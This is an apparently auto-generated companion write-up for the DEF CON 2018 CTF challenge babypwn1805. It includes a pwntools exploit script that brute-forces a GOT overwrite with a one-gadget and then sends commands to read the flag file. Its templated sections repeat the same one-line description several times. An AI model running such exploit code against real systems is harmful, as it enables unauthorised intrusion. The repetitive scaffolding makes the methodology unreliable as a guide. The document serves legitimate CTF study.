# babypwn1805 - pwn

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7B37C7E7D42C1FA3`
> Repository: yuawn/CTF
> Original path: 2018/defcon/babypwn1805/README.md
> Source: https://github.com/yuawn/CTF/blob/21b4244cdae98033b943bbee8c69674510fa7a99/2018/defcon/babypwn1805/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2018
**Difficulty:** 

## Description

Overwrite the pointer of program name, and trigger SSP -> leak information. Get serveral libc. Overwite GOT read with onegadget -> with probability 1/16 (correct libc). /opt/ctf/babypwn/home/flag.

## Concept

Overwrite the pointer of program name, and trigger SSP -> leak information. Get serveral libc. Overwite GOT read with onegadget -> with probability 1/16 (correct libc). /opt/ctf/babypwn/home/flag.

## Objective

Reproduce the documented solution for babypwn1805 - pwn and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Ranking: 22
- Ranking: 22 (command 2)
- Ranking: 22 (command 3)

## Tools

python, pwntools

## Phases

### analysis: Ranking: 22

Overwrite the pointer of program name, and trigger SSP -> leak information. Get serveral libc. Overwite GOT read with onegadget -> with probability 1/16 (correct libc). /opt/ctf/babypwn/home/flag.

```bash
/opt/ctf/babypwn/bin/libs/libc-8548e4731a83e6ed3fc167633d28c21f.so
/babypwn/bin/libs/libc-61f5a3ac836ded55a092041ff497d7fa.so
/babypwn/bin/libs/libc-e9010796528c812dfe1d0c527b07110f.so
```

### analysis: Ranking: 22 (command 2)

Overwrite the pointer of program name, and trigger SSP -> leak information. Get serveral libc. Overwite GOT read with onegadget -> with probability 1/16 (correct libc). /opt/ctf/babypwn/home/flag.

```c
char asdf[1024];
    long long index = 0;
    read(0, asdf+index, 8);
```

### analysis: Ranking: 22 (command 3)

Overwrite the pointer of program name, and trigger SSP -> leak information. Get serveral libc. Overwite GOT read with onegadget -> with probability 1/16 (correct libc). /opt/ctf/babypwn/home/flag.

```python
#!/usr/bin/env python
from pwn import *
import sys
import struct
import hashlib
import random
from threading import Timer

# <REDACTED_FLAG>

def pow_hash(challenge, solution):
    return hashlib.sha256(challenge.encode('ascii') + struct.pack('<Q', solution)).hexdigest()

def check_pow(challenge, n, solution):
    h = pow_hash(challenge, solution)
    return (int(h, 16) % (2**n)) == 0

def solve_pow(challenge, n):
    candidate = 0
    while True:
        if check_pow(challenge, n, candidate):
            return candidate
        candidate += 1

def hit():
    cmd = 'id;LD_PRELOAD='';'
    cmd += 'cat /opt/ctf/babypwn/home/flag;'
    cmd += 'ls -al /opt/ctf/babypwn/home/;'
    y.sendline( cmd )
    print y.recv( 2048 )

host , port = 'e4771e24.quals2018.oooverflow.io' , 31337
y = remote( host , port )

y.recvuntil( ': ' )
challenge = y.recvline().strip()
y.recvuntil( ': ' )
n = int( y.recvline() )
y.sendlineafter( ':' , str( solve_pow(challenge, n) ) )

success( 'Go' )

t = 0.3
y.recvuntil( 'Go\n' )

for i in xrange( 0x10000 ):
    y.send( p64( 0xffffffffffffffc8 ) )
    p = 0xae77
    y.send( p16( p ) )
    t = Timer(1.0, hit)
    t.start()
    y.recvuntil( 'Go' , timeout=1 )
    t.cancel()
```

## Source

- Repository: `yuawn/CTF`
- Path: `2018/defcon/babypwn1805/README.md`
- Commit: `21b4244cdae98033b943bbee8c69674510fa7a99`
- URL: https://github.com/yuawn/CTF/blob/21b4244cdae98033b943bbee8c69674510fa7a99/2018/defcon/babypwn1805/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
